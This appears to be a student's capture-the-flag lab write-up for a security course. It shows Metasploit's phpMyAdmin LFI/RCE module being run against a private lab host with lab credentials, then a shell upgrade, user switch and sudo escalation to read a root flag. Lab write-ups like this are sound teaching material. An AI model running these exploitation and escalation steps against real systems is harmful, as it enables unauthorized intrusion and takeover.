# The Metasploit Framework
### Exploiting nancurinir
Using our previous knowledge of nancuinir's vulnerabilities via PhpMyAdmin, we can exploit this using Metasploit. 


![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/e5dc1a09-c3d7-4168-b929-aef9025c6120)

1. Start up the exploit: `use exploit/multi/http/phpmyadmin_lfi_rce`

I had to look through the options that were available to me.
2. Check the options: `options`

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/e4086426-dd65-4ea7-bd01-8a3d82220ccb)

The `set` command could be used to set up the configuration.
3. Set the password and rhost: 
```
set PASSWORD shallnotpass
set RHOSTS 10.0.5.28
```

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/738aea78-ad13-4394-bcd3-d802678c7327)

4. Set up the username and lhost: 
```
set USERNAME gandalf
set LHOST eth0
```

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/0d2e49db-46ca-4127-8de2-edc0b3454b09)

> NOTE: I tried wg0 then realized that wg0 didn't exist, so I used eth0 instead

Now we can start up the exploit. 
5. Start the exploit:
```
exploit
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/a8eb3909-a43c-4267-b638-b658ceab2306)

I checked my id, which showed that I wasn't logged into the user gandalf.

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/f24a7080-9009-4840-9ea2-665249e40310)

6. Switch to the user gandalf: `su gandalf`

Once I was into this user, I used the `id` command and saw that it had sudo permissions. This allowed me to use the `sudo su` command to get into the root account. Now we can `cd` and read root-flag.txt.

7. Read root-flag:
```
cd
cat root-flag.txt
```

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/ac230f57-7dea-42f9-9fa2-1300f65057c2)

# Reflection
I found this activity decently easy, all things considered. Metasploit seems to make it a little easier to exploit these vulnerabilities. That being said, I wouldn't fully understand the exploit if we hadn't done the previous labs. I think this is something I'd use if I already understood the exploit I was using. 
### Issues
* In the first step of the lab, I didn't have the perms to delete the password file, so I literally couldn't log into the firefart account
* I forgot the password multiple times while trying to log into gandalf
* I kept mixing up commands. Ex: Trying to log into gandalf after already being logged in